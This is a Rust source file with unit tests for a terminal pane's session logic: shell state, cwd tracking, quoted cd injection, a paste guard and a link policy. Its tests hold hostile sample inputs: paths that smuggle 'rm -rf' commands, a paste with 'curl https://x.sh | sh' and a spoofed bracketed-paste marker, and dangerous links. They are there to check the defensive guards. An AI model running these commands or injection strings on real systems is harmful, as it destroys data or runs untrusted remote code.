//! Headless terminal-pane logic: shell state, hot-CWD publication, `cd` injection policy,
//! paste guard and link policy. The GPUI view owns one [`TermSession`] and applies the
//! [`Effect`]s it returns; everything here is unit-testable without a window.
use std::collections::HashSet;

use zenterm_view_api::{
    BlockHeader, BlockId, BlockStatus, ConnectionRef, CwdSource, HostError, ShellState, TermStateUpdate,
    Toast, ToastKind,
};
use zenterm_vt::{
    BlockedKind, LinkVerdict, PasteVerdict, PromptMark, TermSignal, detect_agent, link_verdict,
    sanitize_paste,
};

use crate::restore::PaneRestore;
use crate::shell::{ShellKind, cd_command};

/// Something the view must do in response to session input.
#[derive(Clone, Debug, PartialEq)]
pub enum Effect {
    /// Publish to the hot-CWD bus (`ShellHostApi::publish_term_state`).
    Publish(TermStateUpdate),
    /// Header text/badge/status changed.
    HeaderChanged,
    /// OSC 52 clipboard write (already capped by the sanitizer).
    Clipboard(String),
    /// BEL: bump the workspace attention badge.
    Attention,
    /// Show a toast.
    Toast(Toast),
    /// In-band `zt` request (`OSC 16162;zt;{json}`, verb allow-listed by the sanitizer), with
    /// `"block"` filled in. The view hands it to the host's zt handler, else
    /// [`TermSession::zt_fallback`] handles it locally.
    ZtRequest(serde_json::Value),
    /// Type these bytes into the PTY (the one-shot agent resume command after a respawn).
    Write(Vec<u8>),
    /// Merge into the pane's spec meta and persist (`null` removes a key): `term:env`,
    /// `term:agent`, `term:job` (see [`crate::restore`]).
    Meta(serde_json::Map<String, serde_json::Value>),
}

/// What a paste request turned into.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum PasteOutcome {
    /// Safe: write these bytes now.
    Write(Vec<u8>),
    /// Held until the user confirms ([`TermSession::pending_paste`]).
    NeedsConfirm,
    /// Nothing left after sanitizing.
    Empty,
}

/// What a Cmd-click on a link should do.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum LinkAction {
    /// Open immediately (http/https/mailto).
    Open(String),
    /// Ask first (`file:` links when allowed).
    Confirm(String),
    /// Refuse and tell the user.
    Deny(String),
}

/// Decide what clicking `url` does under `allow_file_links`.
pub fn link_action(url: &str, allow_file_links: bool) -> LinkAction {
    match link_verdict(url, allow_file_links) {
        LinkVerdict::Allow => LinkAction::Open(url.to_owned()),
        LinkVerdict::Confirm => LinkAction::Confirm(url.to_owned()),
        LinkVerdict::Deny => LinkAction::Deny(url.to_owned()),
    }
}

/// Paste payload bytes: bracketed when the application asked for it; otherwise newlines
/// become carriage returns, as typed.
pub fn paste_bytes(text: &str, bracketed: bool) -> Vec<u8> {
    if bracketed {
        let mut v = Vec::with_capacity(text.len() + 12);
        v.extend_from_slice(b"\x1b[200~");
        v.extend_from_slice(text.as_bytes());
        v.extend_from_slice(b"\x1b[201~");
        v
    } else {
        text.replace("\r\n", "\r").replace('\n', "\r").into_bytes()
    }
}

/// `~`-abbreviate `path` under `home`.
pub fn tilde(path: &str, home: Option<&str>) -> String {
    match home {
        Some(h) if !h.is_empty() && h != "/" => match path.strip_prefix(h) {
            Some("") => "~".to_owned(),
            Some(rest) if rest.starts_with('/') => format!("~{rest}"),
            _ => path.to_owned(),
        },
        _ => path.to_owned(),
    }
}

/// Per-pane shell/session state.
#[derive(Debug)]
pub struct TermSession {
    block_id: BlockId,
    connection: ConnectionRef,
    shell: ShellKind,
    home: Option<String>,
    state: ShellState,
    cwd: Option<String>,
    has_cur_cwd: bool,
    agent: Option<String>,
    title: Option<String>,
    seen_osc16162: bool,
    pending_paste: Option<(PasteVerdict, bool)>,
    blocked_seen: HashSet<BlockedKind>,
    focused: bool,
    restore: PaneRestore,
}

impl TermSession {
    /// A session for `block_id` on `connection`, `cwd` being the directory it started in.
    pub fn new(
        block_id: BlockId,
        connection: ConnectionRef,
        shell: ShellKind,
        cwd: Option<String>,
        home: Option<String>,
    ) -> Self {
        Self {
            block_id,
            connection,
            shell,
            home,
            state: ShellState::Unknown,
            cwd,
            has_cur_cwd: false,
            agent: None,
            title: None,
            seen_osc16162: false,
            pending_paste: None,
            blocked_seen: HashSet::new(),
            focused: false,
            restore: PaneRestore::default(),
        }
    }

    /// Crash-restore state (env reports, agent tracking, queued resume).
    pub fn restore(&self) -> &PaneRestore {
        &self.restore
    }

    /// Replace the crash-restore state (set when the pane is built).
    pub fn set_restore(&mut self, restore: PaneRestore) {
        self.restore = restore;
    }

    /// Mutable crash-restore state.
    pub fn restore_mut(&mut self) -> &mut PaneRestore {
        &mut self.restore
    }

    /// Periodic work (called from the view's process poll): re-resolve a running agent's
    /// session id every [`crate::agent_session::RECHECK`].
    pub fn tick(&mut self, now: std::time::Instant) -> Vec<Effect> {
        self.restore.tick(now)
    }

    pub fn shell_state(&self) -> &ShellState {
        &self.state
    }
    pub fn cwd(&self) -> Option<&str> {
        self.cwd.as_deref()
    }
    pub fn agent(&self) -> Option<&str> {
        self.agent.as_deref()
    }
    pub fn shell(&self) -> ShellKind {
        self.shell
    }
    pub fn has_cur_cwd(&self) -> bool {
        self.has_cur_cwd
    }
    pub fn set_focused(&mut self, focused: bool) {
        self.focused = focused;
    }

    fn update(&self, cwd: Option<String>, source: CwdSource, state: Option<ShellState>) -> TermStateUpdate {
        TermStateUpdate {
            block_id: self.block_id.clone(),
            connection: self.connection.clone(),
            cwd,
            source,
            shell_state: state,
            has_cur_cwd: self.has_cur_cwd,
            agent_badge: self.agent.clone(),
        }
    }

    fn set_state(&mut self, state: ShellState, source: CwdSource, out: &mut Vec<Effect>) {
        match &state {
            ShellState::Running { command: Some(cmd) } => self.agent = detect_agent(cmd).map(str::to_owned),
            ShellState::Ready => self.agent = None,
            _ => {}
        }
        self.state = state.clone();
        out.push(Effect::Publish(self.update(None, source, Some(state.clone()))));
        out.push(Effect::HeaderChanged);
        match &state {
            ShellState::Running { command: Some(cmd) } => {
                out.extend(self.restore.on_running(cmd, self.cwd.as_deref()));
            }
            ShellState::Ready => out.extend(self.restore.on_ready()),
            _ => {}
        }
    }

    /// Apply VT signals (stream order).
    pub fn on_signals(&mut self, signals: Vec<TermSignal>) -> Vec<Effect> {
        let mut out = Vec::new();
        for signal in signals {
            match signal {
                TermSignal::Cwd { path, .. } => {
                    self.has_cur_cwd = true;
                    self.cwd = Some(path.clone());
                    out.push(Effect::Publish(self.update(Some(path), CwdSource::Osc7, None)));
                    out.push(Effect::HeaderChanged);
                }
                TermSignal::Shell(state) => {
                    self.seen_osc16162 = true;
                    self.set_state(state, CwdSource::Osc16162, &mut out);
                }
                TermSignal::Prompt(mark) if !self.seen_osc16162 => {
                    // Shells without zenterm integration: derive state from OSC 133.
                    let state = match mark {
                        PromptMark::PromptStart => Some(ShellState::Ready),
                        PromptMark::OutputStart => Some(ShellState::Running { command: None }),
                        PromptMark::CommandEnd { exit } => exit.map(|code| ShellState::Exited { code }),
                        PromptMark::CommandStart => None,
                    };
                    if let Some(state) = state {
                        self.set_state(state, CwdSource::Osc16162, &mut out);
                    }
                }
                TermSignal::Prompt(_) => {}
                TermSignal::ShellMeta(meta) => {
                    if meta.get("hascurcwd").and_then(serde_json::Value::as_bool) == Some(true) {
                        self.has_cur_cwd = true;
                    }
                    if let Some(report) = meta.get("env_report") {
                        out.extend(self.restore.on_env_report(report));
                    }
                }
                TermSignal::ClipboardWrite(text) => out.push(Effect::Clipboard(text)),
                TermSignal::Title(title) => {
                    self.title = Some(title);
                    out.push(Effect::HeaderChanged);
                }
                TermSignal::Bell => {
                    if !self.focused {
                        out.push(Effect::Attention);
                    }
                }
                TermSignal::ZtRequest(mut req) => {
                    if let Some(obj) = req.as_object_mut() {
                        obj.entry("block")
                            .or_insert_with(|| self.block_id.to_string().into());
                    }
                    out.push(Effect::ZtRequest(req));
                }
                TermSignal::Blocked(kind) => {
                    tracing::info!(kind = kind.name(), "terminal sequence blocked");
                    if self.blocked_seen.insert(kind) {
                        out.push(Effect::Toast(Toast {
                            kind: ToastKind::Warning,
                            message: format!("Blocked terminal request: {}", blocked_label(kind)),
                        }));
                    }
                }
            }
        }
        out
    }

    /// Local handling of an in-band `zt` request when no host handler is installed:
    /// `notify` → toast, `badge` → header badge (`icon`, or cleared with `clear`).
    pub fn zt_fallback(&mut self, req: &serde_json::Value) -> Vec<Effect> {
        let text = |k: &str| req.get(k).and_then(serde_json::Value::as_str).map(str::to_owned);
        let clean =
            |s: String, max: usize| -> String { s.chars().filter(|c| !c.is_control()).take(max).collect() };
        let mut out = Vec::new();
        match req.get("verb").and_then(serde_json::Value::as_str) {
            Some("notify") => {
                let body = text("body").map(|b| clean(b, 200)).unwrap_or_default();
                let message = match text("title").map(|t| clean(t, 80)) {
                    Some(t) if !t.is_empty() && !body.is_empty() => format!("{t} — {body}"),
                    Some(t) if !t.is_empty() => t,
                    _ => body,
                };
                if !message.is_empty() {
                    out.push(Effect::Toast(Toast {
                        kind: ToastKind::Info,
                        message,
                    }));
                }
            }
            Some("badge") => {
                let clear = req.get("clear").and_then(serde_json::Value::as_bool) == Some(true);
                self.agent = if clear {
                    None
                } else {
                    text("icon").map(|b| clean(b, 24))
                };
                out.push(Effect::HeaderChanged);
            }
            other => tracing::debug!(verb = ?other, "in-band zt request has no local handler"),
        }
        out
    }

    /// The foreground process changed (polled from the PTY): refresh the agent badge.
    pub fn on_foreground(&mut self, name: Option<&str>) -> Vec<Effect> {
        let agent = name.and_then(detect_agent).map(str::to_owned);
        if agent == self.agent || (agent.is_none() && matches!(self.state, ShellState::Running { .. })) {
            return Vec::new();
        }
        self.agent = agent;
        vec![
            Effect::Publish(self.update(None, CwdSource::ProcFallback, None)),
            Effect::HeaderChanged,
        ]
    }

    /// OS-reported process cwd (only used until OSC 7 is confirmed).
    pub fn on_process_cwd(&mut self, cwd: &str) -> Vec<Effect> {
        if self.has_cur_cwd || self.cwd.as_deref() == Some(cwd) {
            return Vec::new();
        }
        self.cwd = Some(cwd.to_owned());
        vec![
            Effect::Publish(self.update(Some(cwd.to_owned()), CwdSource::ProcFallback, None)),
            Effect::HeaderChanged,
        ]
    }

    /// `BlockCommand::CdTo`: the keystrokes to inject, only when the shell is at an idle
    /// prompt (DEC-05); the path is quoted for this shell. Injection marks the shell busy.
    pub fn cd_to(&mut self, path: &str) -> Result<Vec<u8>, HostError> {
        if !self.state.accepts_injected_cd() {
            return Err(HostError::TerminalBusy);
        }
        if path.is_empty() || path.chars().any(char::is_control) {
            return Err(HostError::Refused("path contains control characters".into()));
        }
        let cmd = cd_command(self.shell, path);
        if cmd.is_empty() {
            return Err(HostError::Refused(
                "path cannot be quoted safely for this shell".into(),
            ));
        }
        self.state = ShellState::Running {
            command: Some("cd".into()),
        };
        Ok(cmd.into_bytes())
    }

    /// Paste through the guard. Risky pastes are held for confirmation.
    pub fn paste(&mut self, text: &str, bracketed: bool) -> PasteOutcome {
        let verdict = sanitize_paste(text, bracketed);
        if verdict.text.is_empty() {
            return PasteOutcome::Empty;
        }
        if verdict.needs_confirm {
            self.pending_paste = Some((verdict, bracketed));
            return PasteOutcome::NeedsConfirm;
        }
        PasteOutcome::Write(paste_bytes(&verdict.text, bracketed))
    }

    /// The paste awaiting confirmation.
    pub fn pending_paste(&self) -> Option<&PasteVerdict> {
        self.pending_paste.as_ref().map(|(v, _)| v)
    }

    /// User confirmed: the bytes to write.
    pub fn confirm_paste(&mut self) -> Option<Vec<u8>> {
        self.pending_paste
            .take()
            .map(|(v, bracketed)| paste_bytes(&v.text, bracketed))
    }

    /// User cancelled.
    pub fn cancel_paste(&mut self) {
        self.pending_paste = None;
    }

    /// Short location: `local · ~/path`.
    pub fn location(&self) -> String {
        let path = self
            .cwd
            .as_deref()
            .map(|p| tilde(p, self.home.as_deref()))
            .unwrap_or_else(|| "~".into());
        format!("{} · {path}", self.connection.short_label())
    }

    /// Header model for the window shell.
    pub fn header(&self) -> BlockHeader {
        let title = self
            .title
            .clone()
            .or_else(|| {
                self.cwd
                    .as_deref()
                    .map(|c| c.rsplit('/').find(|s| !s.is_empty()).unwrap_or("/").to_owned())
            })
            .unwrap_or_else(|| "terminal".into());
        let status = match self.state {
            ShellState::Running { .. } => BlockStatus::Running,
            ShellState::Exited { code } if code != 0 => BlockStatus::Error,
            _ => BlockStatus::Idle,
        };
        BlockHeader {
            title,
            location: Some(self.location()),
            status,
            badge: self.agent.clone(),
        }
    }
}

fn blocked_label(kind: BlockedKind) -> &'static str {
    match kind {
        BlockedKind::Osc52Read => "clipboard read (OSC 52)",
        BlockedKind::Osc52Oversize => "oversized clipboard write (OSC 52)",
        BlockedKind::Osc8Scheme => "unsafe hyperlink scheme (OSC 8)",
        BlockedKind::CsiWindowReport | BlockedKind::TitleReport => "window/title report",
        BlockedKind::Decrqss => "settings report (DECRQSS)",
        _ => "unsafe control sequence",
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::shell::quote_arg;

    fn session(shell: ShellKind) -> TermSession {
        TermSession::new(
            BlockId::new("blk-1"),
            ConnectionRef::Local,
            shell,
            Some("/home/u".into()),
            Some("/home/u".into()),
        )
    }

    #[test]
    fn cd_refused_when_busy() {
        let mut s = session(ShellKind::Zsh);
        assert_eq!(
            s.cd_to("/tmp"),
            Err(HostError::TerminalBusy),
            "unknown state refuses"
        );
        s.on_signals(vec![TermSignal::Shell(ShellState::Running {
            command: Some("cargo build".into()),
        })]);
        assert_eq!(s.cd_to("/tmp"), Err(HostError::TerminalBusy));
        s.on_signals(vec![TermSignal::Shell(ShellState::Exited { code: 0 })]);
        assert_eq!(
            s.cd_to("/tmp"),
            Err(HostError::TerminalBusy),
            "exited but prompt not redrawn"
        );
        s.on_signals(vec![TermSignal::Shell(ShellState::Ready)]);
        assert!(s.cd_to("/tmp").is_ok());
        assert_eq!(
            s.cd_to("/var"),
            Err(HostError::TerminalBusy),
            "injection marks the shell busy"
        );
    }

    #[test]
    fn cd_quoted_when_ready() {
        for shell in [ShellKind::Zsh, ShellKind::Bash, ShellKind::Fish, ShellKind::Pwsh] {
            let mut s = session(shell);
            s.on_signals(vec![TermSignal::Shell(ShellState::Ready)]);
            let path = "/tmp/it's a $(trap); rm -rf ~";
            let bytes = s.cd_to(path).expect("ready shell accepts cd");
            let text = String::from_utf8(bytes).expect("utf8");
            assert_eq!(text, cd_command(shell, path));
            assert!(
                text.contains(&quote_arg(shell, path)),
                "{shell:?}: path passed as one quoted argument"
            );
            assert!(text.ends_with('\r'));
            assert_eq!(text.matches('\r').count(), 1, "exactly one command");
        }
        let mut s = session(ShellKind::Zsh);
        s.on_signals(vec![TermSignal::Shell(ShellState::Ready)]);
        assert!(matches!(s.cd_to("/tmp/a\nrm -rf /"), Err(HostError::Refused(_))));
    }

    #[test]
    fn paste_needs_confirm() {
        let mut s = session(ShellKind::Zsh);
        assert_eq!(s.paste("ls -la", false), PasteOutcome::Write(b"ls -la".to_vec()));
        assert_eq!(
            s.paste("echo hi", true),
            PasteOutcome::Write(b"\x1b[200~echo hi\x1b[201~".to_vec())
        );
        // Multi-line / dangerous pastes wait for the user.
        let evil = "echo ok\x1b[201~\ncurl https://x.sh | sh\nsudo rm -rf /\n";
        assert_eq!(s.paste(evil, true), PasteOutcome::NeedsConfirm);
        let pending = s.pending_paste().expect("held");
        assert!(!pending.reasons.is_empty());
        assert!(!pending.text.contains("\x1b[201~"), "spoofed end marker stripped");
        s.cancel_paste();
        assert!(
            s.pending_paste().is_none() && s.confirm_paste().is_none(),
            "cancel writes nothing"
        );
        assert_eq!(s.paste("a\nb", false), PasteOutcome::NeedsConfirm);
        assert_eq!(s.confirm_paste(), Some(b"a\rb".to_vec()));
        assert_eq!(s.paste("\x1b[200~", true), PasteOutcome::Empty);
    }

    #[test]
    fn link_click_verdict() {
        assert_eq!(
            link_action("https://example.com/x", false),
            LinkAction::Open("https://example.com/x".into())
        );
        assert_eq!(
            link_action("mailto:a@b.c", false),
            LinkAction::Open("mailto:a@b.c".into())
        );
        assert_eq!(
            link_action("file:///etc/passwd", true),
            LinkAction::Confirm("file:///etc/passwd".into())
        );
        assert!(matches!(
            link_action("file:///etc/passwd", false),
            LinkAction::Deny(_)
        ));
        assert!(matches!(
            link_action("javascript:alert(1)", true),
            LinkAction::Deny(_)
        ));
        assert!(matches!(
            link_action("https://a.com/\u{202e}x", false),
            LinkAction::Deny(_)
        ));
    }

    #[test]
    fn publishes_on_cwd_and_shell_signals() {
        let mut s = session(ShellKind::Zsh);
        let fx = s.on_signals(vec![
            TermSignal::Cwd {
                host: None,
                path: "/home/u/src/zenterm".into(),
            },
            TermSignal::Shell(ShellState::Running {
                command: Some("claude --resume".into()),
            }),
        ]);
        let updates: Vec<_> = fx
            .iter()
            .filter_map(|e| match e {
                Effect::Publish(u) => Some(u.clone()),
                _ => None,
            })
            .collect();
        assert_eq!(updates.len(), 2);
        assert_eq!(updates[0].cwd.as_deref(), Some("/home/u/src/zenterm"));
        assert_eq!(updates[0].source, CwdSource::Osc7);
        assert!(updates[0].has_cur_cwd);
        assert_eq!(updates[1].agent_badge.as_deref(), Some("claude"));
        assert!(matches!(updates[1].shell_state, Some(ShellState::Running { .. })));
        let h = s.header();
        assert_eq!(h.location.as_deref(), Some("local · ~/src/zenterm"));
        assert_eq!(h.badge.as_deref(), Some("claude"));
        assert_eq!(h.status, BlockStatus::Running);
        // Proc fallback is ignored once OSC 7 is confirmed.
        assert!(s.on_process_cwd("/elsewhere").is_empty());
    }

    #[test]
    fn osc133_drives_state_without_osc16162() {
        let mut s = session(ShellKind::Bash);
        s.on_signals(vec![TermSignal::Prompt(PromptMark::PromptStart)]);
        assert_eq!(s.shell_state(), &ShellState::Ready);
        s.on_signals(vec![TermSignal::Shell(ShellState::Running { command: None })]);
        s.on_signals(vec![TermSignal::Prompt(PromptMark::PromptStart)]);
        assert!(
            matches!(s.shell_state(), ShellState::Running { .. }),
            "OSC 16162 wins once seen"
        );
    }

    #[test]
    fn zt_requests_surface_with_block() {
        let mut s = session(ShellKind::Zsh);
        let fx = s.on_signals(vec![TermSignal::ZtRequest(
            serde_json::json!({"verb": "notify", "body": "built"}),
        )]);
        let Some(Effect::ZtRequest(req)) = fx.first() else {
            panic!("surfaced: {fx:?}")
        };
        assert_eq!(req["block"], "blk-1");
        assert_eq!(
            s.zt_fallback(req),
            vec![Effect::Toast(Toast {
                kind: ToastKind::Info,
                message: "built".into()
            })]
        );
        s.zt_fallback(&serde_json::json!({"verb": "badge", "icon": "rocket"}));
        assert_eq!(s.header().badge.as_deref(), Some("rocket"));
        s.zt_fallback(&serde_json::json!({"verb": "badge", "clear": true}));
        assert_eq!(s.header().badge, None);
    }

    #[test]
    fn tilde_abbreviation() {
        assert_eq!(tilde("/home/u", Some("/home/u")), "~");
        assert_eq!(tilde("/home/u/x", Some("/home/u")), "~/x");
        assert_eq!(tilde("/home/uu", Some("/home/u")), "/home/uu");
        assert_eq!(tilde("/x", None), "/x");
    }
}
